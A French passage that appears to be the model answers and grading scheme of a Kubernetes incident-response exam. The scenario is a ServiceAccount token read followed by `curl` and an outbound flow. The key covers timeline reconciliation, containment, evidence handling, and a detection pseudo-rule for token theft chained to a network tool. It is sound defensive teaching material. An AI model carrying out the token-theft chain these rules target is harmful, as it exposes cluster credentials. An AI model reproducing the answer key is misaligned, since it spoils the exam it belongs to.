**Lecture de référence** : Falco à `07:30:59Z`, Tetragon à `07:31:00Z`, Hubble à `07:31:02Z` (sous réserve de l'anomalie). **Lecture alternative** : si le champ horodaté est déjà en UTC et que l'annotation `clock=node-local+02` décrit seulement la configuration locale sans avoir été appliquée, les trois événements sont à `09:30:59Z`, `09:31:00Z`, `09:31:02Z`. Dans les deux cas, l'ordre causal est le même (lecture, exécution, flux), avec un écart de 1 à 3 secondes ; seule la position par rapport à l'audit et au SIEM change.

**Incohérence à signaler** : avec la lecture de référence, l'audit `get secrets` à `09:32:10Z` survient environ **2 h 1 min** après la lecture du jeton, alors que le SIEM ouvre ses alertes à `09:33:00Z`. Avec la lecture alternative, l'audit est à environ **1 min 8 s** après Hubble et les alertes à environ **2 min** après les événements, ce qui est plus cohérent avec la chronologie de réponse. Cette observation ne permet pas de trancher : il faut vérifier la configuration de l'agent, le champ brut (epoch ou chaîne avec fuseau), le log d'audit et l'heure du contrôleur. La réponse attendue doit **signaler cette ambiguïté** et non présenter une conversion comme certaine.

#### B. Chronologie de référence

| Heure UTC (lecture de référence) | Événement | Source | Analyse |
|---|---|---|---|
| `~07:30:59Z` | Lecture du jeton du ServiceAccount par `cat` dans `risk-worker-7c9` | Falco | Fait observé ; l'accès en lecture a été détecté ; le contenu exact lu n'est pas dans l'alerte |
| `~07:31:00Z` | `execve /usr/bin/curl` avec parent `/bin/sh` dans le même pod | Tetragon | Exécution observée ; l'outil réseau est lancé ; `exec_id=exec-7f3a` fourni |
| `~07:31:02Z` | Flux `ALLOWED` vers `10.244.4.17:443`, DNS `telemetry-sync.example.net` | Hubble | Flux réseau autorisé par le datapath ; le succès applicatif et le contenu ne sont pas prouvés |
| `09:32:10Z` | `get secrets` dans `trading-a` par `system:serviceaccount:trading-a:risk-worker`, sourceIP `10.244.3.21` | Audit K8s | Fait distinct : utilisation d'une identité SA pour une action API ; l'auteur exact et le pod source restent à confirmer |
| `09:33:00Z` | Deux alertes `high` (Falco et Tetragon), sans `correlation_id` commun | SIEM | Agrégation/ingestion ; les deux alertes ne sont pas deux incidents distincts |
| `09:36:00Z` | Rollback manuel du Deployment par l'ingénieur ; création de `risk-worker-8d2` | Plateforme | Mesure de remédiation potentielle ; ne prouve pas la containment de l'ancien pod |
| `09:36:20Z` | Suppression de l'ancien pod `risk-worker-7c9` | Plateforme | Perte potentielle de preuves volatiles ; à corréler avec l'ordre de collecte |
| `09:37:00Z` | File OTel locale de 312 Mo, `export_failed_log_records` en hausse depuis `09:20Z`, Falco drops=0, Tetragon ringbuf drops=14 depuis `09:00` | Métriques | Indices de pertes/retards de télémétrie ; ne remplacent pas une preuve d'absence d'événements |

**Éléments antérieurs et tendances** : les échecs d'export OTel commencent à `09:20Z`, soit avant la séquence (dans les deux lectures) ; la file locale de 312 Mo s'accumule. Les 14 drops Tetragon sont un cumul depuis `09:00Z`, pas nécessairement survenus pendant l'incident ; ils ne permettent pas de dire quels événements ont été perdus. `Falco drops=0` ne couvre que Falco.

**Lecture alternative** : ajoutez 2 heures aux trois événements du nœud (`09:30:59Z`, `09:31:00Z`, `09:31:02Z`) et conservez les autres heures telles quelles. La chronologie devient alors beaucoup plus resserrée autour de `09:30Z`–`09:36Z`. Le rapport doit indiquer laquelle des deux lectures il retient, pourquoi, et demander la vérification des logs bruts.

#### C. Rattachement ATT&CK et matrice

| Signal | Tactique probable | Technique candidate | Précision |
|---|---|---|---|
| Falco : lecture du jeton | Credential Access (TA0006) | T1552.001 *Unsecured Credentials: Credentials In Files* et/ou T1528 *Steal Application Access Token* | Le jeton de SA est à la fois un secret de fichier et un jeton applicatif ; ne pas compter deux techniques comme deux preuves distinctes |
| Tetragon : `execve /usr/bin/curl` | Execution (TA0002) | T1059.004 *Command and Scripting Interpreter: Unix Shell* si le shell est le vecteur ; T1105/T1071.001 selon l'usage réseau | L'exécution de `curl` seule ne prouve ni transfert d'outil ni protocole C2 |
| Hubble : flux `ALLOWED` vers `telemetry-sync.example.net:443` | Command and Control (TA0011) ou Exfiltration (TA0010) | T1071.001 *Web Protocols* ou T1041 *Exfiltration Over C2 Channel* | Hypothèse à confirmer ; `ALLOWED` ne prouve ni payload ni exfiltration ; l'IP `10.244.4.17` doit être rattachée à un pod/service ou à une sortie |
| Audit : `get secrets` par le SA | Credential Access / Collection (TA0006/TA0009) | T1552.001 ou T1528 | Fait API distinct ; l'auteur peut être le pod compromis ou un autre porteur du SA ; le champ `responseStatus` manque |
| Suppression/rollback | Impact potentiel sur la preuve, pas action ATT&CK | Non applicable | Ne pas confondre avec une action de l'attaquant ; c'est une réponse opérationnelle |

Les techniques sont des **hypothèses de travail**. La matrice doit aussi pouvoir exprimer l'incertitude : « accès aux identifiants confirmé », « exécution confirmée », « flux réseau autorisé confirmé », « exfiltration réussie non confirmée », « accès aux secrets par le même acteur non confirmé ».

#### D. Confirmations, doublons, faits manquants, impact et hypothèses

**Confirmations** : ouverture du jeton par Falco, exécution de `curl` par Tetragon, flux autorisé par Hubble, requête API `get secrets` authentifiée avec le SA dans l'audit, alertes SIEM et métriques OTel. Ce sont des observations sourcées ; elles ne prouvent pas toutes le succès métier.

**Doublons probables** : une alerte SIEM dérivée de l'événement Falco et l'événement Falco brut sont le même fait ; de même pour Tetragon. Deux alertes SIEM (une Falco, une Tetragon) ne signifient pas deux incidents : elles couvrent deux actions distinctes (lecture puis exécution) ou, si le SIEM a dupliqué un même événement, un doublon à dédupliquer. `get secrets` est une action API **distincte** de la lecture du jeton, même si elle peut en être la conséquence. Le flux Hubble est un fait réseau distinct. Comptez les **faits uniques**, pas les lignes d'alerte.

**Faits manquants** :

- identité stable du pod : `pod UID`, `container ID`, image digest, `exec_id` exploitable et `pod IP` au moment des faits ;
- arbre de processus complet (parent, command line de `curl`, éventuel shell intermédiaire), utilisateur dans le conteneur, résultat de l'ouverture du jeton ;
- portée RBAC réelle du ServiceAccount `risk-worker` (lecture des secrets ? quels namespaces ? quelles ressources ?) et validité/expiration/audience du jeton ;
- contenu complet de l'audit `get secrets` : `requestID`, `user.username`, `user.uid`, `sourceIPs`, `userAgent`, `verb`, `resource`, `namespace`, `responseStatus` ; mapping de `10.244.3.21` vers un pod/SA ;
- destination `10.244.4.17` : pod/service/identité Cilium, propriétaire, nom DNS, résolution exacte ; `telemetry-sync.example.net` n'est pas nécessairement une destination Internet malveillante ;
- volume, contenu et protocole applicatif du flux ; pas de preuve L7/TLS, pas de code HTTP, pas de payload ;
- événements bruts complets, avec fuseau, epoch et configuration de collecte ; direction exacte de l'écart NTP ;
- contenu de la file OTel, détail des 14 drops Tetragon, éventuels drops du SIEM ;
- preuves collectées avant la suppression du pod (logs, état mémoire, fichiers) et sort de `risk-worker-8d2` (même image ? même SA ? rollback réel ?) ;
- mesures de révocation/rotation du jeton et accès API postérieurs.

**Impact potentiel** : compromission possible d'un jeton de ServiceAccount utilisé par `risk-worker`, avec accès API à qualifier selon les RBAC ; risque de confidentialité et d'intégrité pour `trading-a`, les secrets et les calculs de risque ; si le flux sortant a transporté des données, risque d'exfiltration. L'incident survient pendant l'ouverture des marchés, ce qui augmente l'enjeu de disponibilité et de confiance, mais **les extraits ne prouvent pas** une fuite de données, une manipulation de marché ou un impact sur les positions. Une fois le périmètre RBAC vérifié, l'impact réel peut être limité ; inversement, un SA trop permissif peut élargir le rayon d'action.

**Hypothèses non confirmables avec ces seuls extraits** :

- que le flux vers `10.244.4.17:443` soit une exfiltration Internet : l'IP est privée et peut correspondre à un pod, un Service interne ou une sortie NAT ; `telemetry-sync.example.net` ne suffit pas à qualifier la destination ;
- que `telemetry-sync.example.net` soit légitime ou malveillant ;
- que l'audit `get secrets` soit le fait du même processus que la lecture du jeton (mapping IP/pod/temps incomplet) ;
- que le jeton ait été accepté pour d'autres actions ou que les secrets aient été lus ;
- que le rollback ait corrigé la cause ou supprimé la persistance ;
- que les 14 drops Tetragon ou les 312 Mo en file OTel concernent cet incident ;
- que les heures `Z` soient réellement UTC malgré l'annotation locale +02.

### E.10.2 Question 2 : Collecte, confinement et décision (6 points)

**Réponse immédiate à l'ingénieur à 09:36** : « **Ne supprimez pas le pod maintenant.** Le pod est notre principale scène de crime numérique ; une suppression détruit les logs applicatifs, l'état mémoire, les fichiers ouverts et les identifiants de conteneur. Nous le confinons réseau, nous collectons et hashons les preuves, puis nous révoquons l'identité et décidons d'une suppression ou d'un redémarrage contrôlé. »

#### Ordre des actions recommandé

1. **Geler les actions destructrices** : demander à l'ingénieur de suspendre la suppression et, si possible, de ne pas écraser l'ancien pod par le rollback. Si le rollback est déjà en cours comme mesure de sécurité, ne l'annulez pas à l'aveugle : capturez immédiatement l'état de l'ancien pod (`risk-worker-7c9`) et du nouveau (`risk-worker-8d2`), puis vérifiez que le nouveau ne réutilise pas l'image ou la configuration compromise. Interdisez toute suppression de namespace, tout redémarrage de nœud et toute rotation non journalisée.
2. **Confiner le réseau sans supprimer** : appliquez une politique Cilium de quarantaine `ingress: []` et `egress: []` ciblant uniquement l'ancien pod, par des labels suffisamment précis (par exemple nom de pod/`pod-template-hash` de l'ancien ReplicaSet, ou tout sélecteur unique vérifié). Testez que le nouveau pod `risk-worker-8d2` n'est pas touché. Bloquez DNS, API Kubernetes et sorties ; vérifiez avec une nouvelle connexion et Hubble (`DROPPED`). La quarantaine réseau préserve le pod en cours d'exécution tout en arrêtant la propagation.
3. **Préserver et collecter avant toute suppression** : collectez immédiatement, en parallèle et avec horodatage UTC, les éléments volatils : `kubectl get pod`, `describe`, événements, logs de tous les conteneurs, UID/ID conteneur/image digest, état CRI, liste des processus et arbre parent (si accessible sans altérer), variables d'environnement non secrètes, volumes, ServiceAccount et RBAC, politiques réseau, images et révisions du Deployment, journaux Falco/Tetragon/Hubble/audit, métriques OTel et contenu de la file locale si récupérable. Scellez et hachez chaque artefact (SHA-256), consignez la chaîne de custody, limitez l'accès et placez les données sous rétention/légal hold. Ne copiez pas les jetons en clair dans le rapport ; conservez au besoin leur hash et leurs métadonnées.
4. **Révoquer et faire tourner l'identité compromise** : retirez les permissions RBAC du SA `risk-worker` si elles ne sont plus nécessaires, faites révoquer/renouveler ses jetons et les secrets qu'il pouvait lire, et vérifiez l'effet. La révocation peut être lancée tôt si le risque actif est élevé, mais ne supprimez pas le pod avant d'avoir capturé les métadonnées utiles. Ne partez pas du principe que supprimer le SA suffit : le processus peut détenir une copie, et d'autres pods peuvent utiliser le même SA ; vérifiez l'audit, les RoleBindings/ClusterRoleBindings et les tokens projetés. Faites tourner les secrets accessibles et surveillez toute utilisation postérieure.
5. **Délimiter le périmètre** : recherchez d'autres pods, conteneurs, images ou nœuds affectés ; vérifiez si `risk-worker-8d2` utilise toujours l'image compromise ou le même SA ; identifiez la destination `10.244.4.17`, le service DNS et les flux associés ; examinez les accès API et la persistance (CronJob, DaemonSet, webhook, clés SSH, secrets). Si le nœud est compromis ou si l'attaquant a un accès privilégié, isolez-le et impliquez l'équipe infrastructure ; ne vous limitez pas au pod.
6. **Décider de tuer un processus ou de préserver le pod** : privilégiez la quarantaine et la préservation tant qu'il n'y a pas de dommage actif incontrôlable. Tuez un processus ou un conteneur de façon ciblée (par exemple via une politique Tetragon `Sigkill` revue, ou via le runtime) si une destruction, un chiffrement, une exfiltration active, une élévation de privilèges ou une propagation latérale est en cours et que le confinement réseau ne suffit pas. Avant le kill, collectez ce qui peut l'être ; après, documentez l'heure, la cible, le signal, le résultat et ce qui a été perdu. Un kill ne « répare » pas un jeton déjà exfiltré.
7. **Journaliser chaque décision** : consignez en UTC l'acteur, l'heure, la décision, la justification, l'approbateur, la commande/manifeste, le résultat et les hashes des preuves. Exemple de champs : `timestamp_utc`, `incident_id`, `decision`, `actor`, `approver`, `scope`, `command`, `result`, `evidence_sha256`, `next_step`. Le journal fait partie du dossier d'audit.

#### Ce que l'on ne fait pas, et pourquoi

- **Supprimer immédiatement le pod** : détruit la mémoire, les logs locaux, les fichiers ouverts et les identifiants de conteneur ; le jeton déjà copié resterait valide. La suppression peut être justifiée plus tard, après collecte et révocation.
- **Supprimer le namespace ou l'ensemble du Deployment** : élargit l'impact opérationnel et détruit des preuves ; peut créer une panne de calcul de risque pendant l'ouverture des marchés.
- **Redémarrer ou réinitialiser le nœud** : perte de l'état volatil et des preuves, interruption de services colocalisés, sans garantie d'éradication.
- **Appliquer un blocage réseau trop large** : peut couper `trading-a`, les autres tenants ou les flux légitimes ; il faut un sélecteur exact et un test sur `risk-worker-8d2`.
- **Se fier au seul rollback** : le nouveau pod peut hériter de l'image compromise, d'une configuration ou d'un secret ; vérifiez l'image, le SA et les accès.
- **Lancer des commandes arbitraires dans le pod compromis** : peut modifier l'état ou alerter l'attaquant ; utilisez des collectes en lecture seule, le runtime et les journaux déjà émis.
- **Supprimer le SA avant d'avoir capturé les métadonnées et les preuves** : on perd la compréhension de la portée RBAC ; toute révocation doit être journalisée et suivie d'une vérification.
- **Conclure depuis `Falco drops=0`** : les pertes Tetragon, OTel et SIEM restent possibles ; documentez les angles morts.

#### Traitement du jeton et des flux sortants

Le jeton de SA doit être traité comme **compromis** : vérifier ses permissions effectives (`kubectl auth can-i --list --as=system:serviceaccount:trading-a:risk-worker`), lister les API appelées après la lecture, révoquer/rotationner le SA et les secrets associés, et contrôler les autres pods qui l'utilisent. Bloquez les sorties non nécessaires par une politique Cilium en allow-list (ou la quarantaine du pod), puis, en sortie de crise, une politique egress durable. Vérifiez l'efficacité sur une nouvelle connexion et les preuves Hubble. Si le tueur de processus est utilisé, ciblez le binaire ou le conteneur, jamais tout le namespace.

### E.10.3 Question 3 : Détection, corrélation et limites (4 points)

#### Logique de corrélation

Une alerte de haute confiance doit regrouper des **faits distincts** sous un même épisode, sans compter deux fois le même événement source. Exemple de logique :

```text
incident_seed:
  source=Falco ET action=open_read ET fichier=.../serviceaccount/token
  ET pod.namespace=trading-a ET pod=risk-worker-7c9

correlate dans une fenêtre de 5 minutes après normalisation UTC :
  (1) lecture du jeton (Falco)
  (2) execution d'un outil réseau ou tcp_connect (Tetragon) dans le même pod_uid/container_id
  (3) flux sortant autorisé ou refusé vers une destination non habituelle (Hubble)
  (4) événement Audit get secrets pour le même service_account_uid (si disponible)

group keys: cluster, namespace, pod_uid, container_id, service_account_uid
event keys: source_event_id pour la déduplication
sequence: (1) -> (2) -> (3) -> (4), avec tolérances de temps par nœud
severity: high si (1)+(2) ou (1)+(3) ; critical si (4) confirme un accès sensible
```

Le `correlation_id` doit être stable pour l'épisode (par exemple `cluster:namespace:pod_uid:fenêtre`), mais les faits conservent leurs identifiants de source. Dédupliquez par `(source, source_event_id)` ou par empreinte canonique d'un même événement ; ne fusionnez pas la lecture, l'exécution et la requête API en un seul compteur. Si deux alertes proviennent de la même règle Falco, c'est un doublon ; si l'une est Falco et l'autre Tetragon, ce sont deux sources pour deux actions ou une même action vue différemment selon la règle, vérifiez la sémantique avant de compter. Affichez la confiance et les faits manquants plutôt qu'un score opaque.

#### Binaire réseau renommé

Ne dépendez pas de `proc.name=curl`. Détectez des **comportements et des chaînes d'exécution** : lecture du jeton puis exécution d'un binaire éphémère, ligne de commande suspecte, parent shell, hash/ELF/chemin, `execveat`, interpréteurs, appels `tcp_connect`/`connect` (Tetragon) et flux réseau (Hubble) corrélés au même pod. Utilisez des règles Falco sur l'accès aux fichiers sensibles, la descendance de processus et les arguments, et Tetragon sur `tcp_connect` et `security_file_permission`. Si le binaire est copié puis renommé, le hash et l'inode peuvent aider ; s'il est supprimé, les événements d'exécution et le comportement réseau restent des signaux. L'audit API et le volume de données complètent. Testez avec un binaire renommé dans le lab pour vérifier que la règle ne repose pas sur le seul nom.

#### Chiffrement et absence d'inspection L7

Avec TLS, Hubble ne voit pas le payload, mais les appels système de lecture de jeton et d'exécution restent visibles via Falco/Tetragon ; le DNS, le SNI (sauf ECH), l'IP/ASN, le port, les volumes et la durée des flux restent des métadonnées utiles. Utilisez une politique egress et une résolution DNS maîtrisée, la réputation des destinations, les compteurs d'octets et, si c'est autorisé et compatible, une inspection TLS par uprobes sur une bibliothèque déterminée. Ne supposez pas que le chiffrement rend l'attaque invisible ; ne supposez pas non plus qu'il vous donne le contenu. Corrélez l'audit API et les journaux applicatifs pour le succès.

#### Angles morts révélés par l'épisode et mitigations

| Angle mort | Ce que l'épisode montre | Mitigation |
|---|---|---|
| Horloges et fuseaux | +3 s sur `prod-node-2`, `Z` contradictoire avec `node-local+02`, audit/SIEM désalignés | Forcer UTC sur tous les agents et collecteurs, supprimer les conversions locales, surveiller l'offset NTP, alerter au-delà d'un seuil, conserver l'epoch et le fuseau brut |
| Pipeline OTel | `export_failed_log_records` en hausse depuis `09:20Z`, file locale de 312 Mo | Surveiller les erreurs d'export, la profondeur de file et le disque, dimensionner les buffers, prévoir backpressure/reprise, alerter sur le lag, préserver la file avant écrasement |
| Buffer Tetragon | 14 drops cumulés depuis `09:00Z` | Dimensionner le ring buffer, agréger/filtrer à la source, surveiller les drops par agent et par nœud, tester en charge, alerter et indiquer les trous de couverture |
| Suppression du pod | `risk-worker-7c9` supprimé à `09:36:20Z` avant collecte complète | Quarantaine plutôt que suppression, légal hold, collecte automatique pré-suppression, RBAC restreignant les suppressions, journaux immuables |
| Visibilité L7/TLS | Flux vers `10.244.4.17:443` autorisé, sans contenu ni code HTTP | DNS/SNI/NetFlow, métriques de volume, inspection TLS ciblée et légale, allow-list egress, journaux applicatifs |
| Confiance excessive dans les compteurs | `Falco drops=0` mais OTel et Tetragon en difficulté | Tableau de bord par source, SLO de perte et de latence, ne jamais extrapoler un zéro local à toute la chaîne |

À ces angles morts s'ajoutent la rétention insuffisante, l'absence de `correlation_id` dans le SIEM, les flux hors Cilium (`hostNetwork`, hôte), les erreurs d'audit ou les règles trop larges. Chaque mitigation doit avoir un propriétaire et un indicateur.

### E.10.4 Question 4 : Audit, communication et amélioration (4 points)

#### Dossier de preuves minimal

Pour un audit DORA/NIS2 et pour la direction des risques, constituez un dossier unique, indexé, à accès restreint, avec pour chaque pièce : source, date/heure UTC, collecteur, périmètre, hash SHA-256, statut d'intégrité et chaîne de custody. Le dossier minimal contient :

- l'identifiant de l'incident, la qualification, les niveaux de gravité et les décisions ;
- les événements bruts Falco, Tetragon, Hubble, audit K8s, SIEM et métriques OTel, avec les requêtes/versions de règles ;
- la chronologie normalisée UTC, les conversions et les incertitudes (dont l'écart +3 s et le fuseau) ;
- les manifestes et états du pod, du Deployment, des images, des ServiceAccounts et des RBAC, avec les preuves de collecte avant suppression ;
- les politiques réseau et les journaux de confinement, les preuves Hubble `DROPPED` et le statut du pod ;
- les preuves de révocation/rotation des jetons et secrets, et les accès API postérieurs ;
- le journal des décisions et des communications, les analyses d'impact et de cause racine, les actions correctives et les indicateurs ;
- les preuves de rétention, de sauvegarde et de restauration, et les éventuels manques de télémétrie (drops, file OTel).

Ne stockez pas de jeton en clair ; utilisez un hash ou un coffre scellé avec accès journalisé. L'auditabilité repose sur l'authenticité de la source, l'intégrité cryptographique, la complétude documentée (y compris les pertes connues), la traçabilité des accès et la reproductibilité de la chronologie. Les obligations exactes DORA/NIS2 dépendent de l'entité et de la qualification de l'incident : faites valider par les fonctions conformité/juridique plutôt que d'affirmer une conformité automatique.

#### Plan de communication

| Moment | Destinataire | Message et canal | Trace |
|---|---|---|---|
| Immédiat (appel 09:36) | Ingénieur de garde | Ne pas supprimer le pod ; quarantaine et collecte ; ne pas modifier l'image | Journal décision |
| Dans les minutes | Incident commander / SOC | Ouverture du cas, périmètre initial, preuves, actions de confinement | Ticket incident |
| Court terme | CISO, direction des risques, juridique/conformité | Qualification préliminaire, impact potentiel sur secrets/trading, obligations DORA/NIS2 à évaluer | Compte rendu |
| Court terme | Exploitation/trading | Mesures de confinement et impact sur les calculs de risque ; éviter toute fuite de détail sensible | Message opérationnel |
| Selon procédure | Autorités/DPO si requis | Notification dans les délais légaux applicables, après validation juridique | Accusé et dossier |
| En continu | Direction et parties prenantes | Mises à jour factuelles à intervalle défini, sans attribution prématurée | Journal de communication |

Un seul porte-parole pour l'externe ; pas de détail sur les jetons, les faiblesses non corrigées ou les hypothèses non vérifiées. Consignez qui a dit quoi, quand et sur quel canal.

#### Actions correctives prioritaires et indicateurs

1. **Normalisation temporelle et synchronisation** : corriger l'écart de `prod-node-2`, forcer l'UTC dans tous les agents et pipelines, supprimer les horodatages locaux ambiguës, surveiller l'offset NTP et la cohérence des sources. Indicateurs : 100 % des sources critiques en UTC, écart NTP maximal inférieur à 100 ms (ou seuil défini), aucune anomalie de fuseau sur 30 jours, alerte en moins de 5 minutes au-delà du seuil, et chronologie d'incident réconciliée à ±1 s.
2. **Durabilité et observabilité du pipeline** : surveiller `export_failed_log_records`, la file locale, la profondeur et la rétention, les drops Tetragon/Falco/SIEM ; ajouter backpressure, disque durable, rejeu, et alertes. Indicateurs : alerte d'échec d'export en moins de 5 minutes, file sous 80 % de capacité, zéro perte silencieuse sur un test de rejeu, et tableau de bord par source et par nœud.
3. **Option** : protection des preuves avant suppression (légal hold, webhook de pré-suppression, collecte automatique et stockage WORM) ; indicateur : 100 % des pods critiques ont logs/métadonnées hashés avant suppression et un test de restauration réussi.

#### Fiabilité de la détection et des métriques

Ce que l'on peut affirmer avec une confiance élevée : une lecture du jeton et l'exécution de `curl` ont été observées dans le pod ; un flux réseau a été autorisé ; une requête API `get secrets` a été authentifiée avec le SA dans l'audit. La séquence causale est plausible et renforcée par l'ordre temporel, mais les horloges et l'identité exacte du pod source de l'audit ne sont pas confirmées. L'exfiltration réussie, l'accès effectif aux secrets, l'identité de l'attaquant et l'impact sur le trading **ne sont pas établis** par les extraits.

La complétude de la détection est **dégradée** : les exports OTel échouent depuis `09:20Z` avec 312 Mo en file, 14 événements Tetragon ont été perdus (cumul depuis `09:00Z`), le pod a été supprimé à `09:36:20Z`, et le SIEM n'avait pas de `correlation_id` commun. `Falco drops=0` ne prouve rien pour les autres maillons. Les 312 Mo ne permettent pas de calculer le nombre d'événements perdus, et les 14 drops ne permettent pas de dire s'ils concernent l'incident. Il faut donc présenter la détection comme **réelle mais incomplète**, la chronologie comme **probable avec incertitude**, et l'impact comme **potentiel, non confirmé**, jusqu'à obtention des preuves manquantes.

## E.11 Barème synthétique et pièges de notation

| Partie | Détail | Points |
|---|---|---|
| Question 1 | Conversion UTC et incertitudes (2), chronologie et ATT&CK (2), confirmations/doublons/manques et impact (2) | 6 |
| Question 2 | Préservation et ordre des actions (2), confinement gradué et révocation (2), refus justifiés, décisions et journal UTC (2) | 6 |
| Question 3 | Logique de corrélation et clés stables (2), limites et mitigations (2) | 4 |
| Question 4 | Dossier de preuves et communication (2), actions correctives, indicateurs et prudence sur les métriques (2) | 4 |

**Pièges de notation** :

- additionner les heures locales et les heures UTC, ou appliquer la dérive de 3 s à l'audit/SIEM sans justification ;
- présenter une conversion unique comme certaine sans signaler la contradiction `Z`/`node-local+02` ;
- compter l'alerte SIEM et l'événement brut comme deux faits distincts ;
- conclure à une exfiltration réussie parce que Hubble affiche `ALLOWED` ;
- proposer de supprimer immédiatement le pod ou de « réinitialiser » le nœud ;
- oublier la révocation/rotation du jeton et la vérification RBAC ;
- ne pas mentionner les pertes Tetragon/OTel, la suppression du pod ou le manque de corrélation SIEM ;
- promettre une conformité DORA/NIS2 automatique sans qualification juridique ;
- publier un jeton ou un secret dans le rapport.

Les corrigés des TP et de l'examen sont des références pédagogiques : adaptez les commandes, les versions et les manifestes à votre environnement, et documentez systématiquement les écarts. La qualité d'une réponse se mesure autant à la preuve produite qu'à la lucidité sur ses limites.
<!-- DETAIL:FIN -->
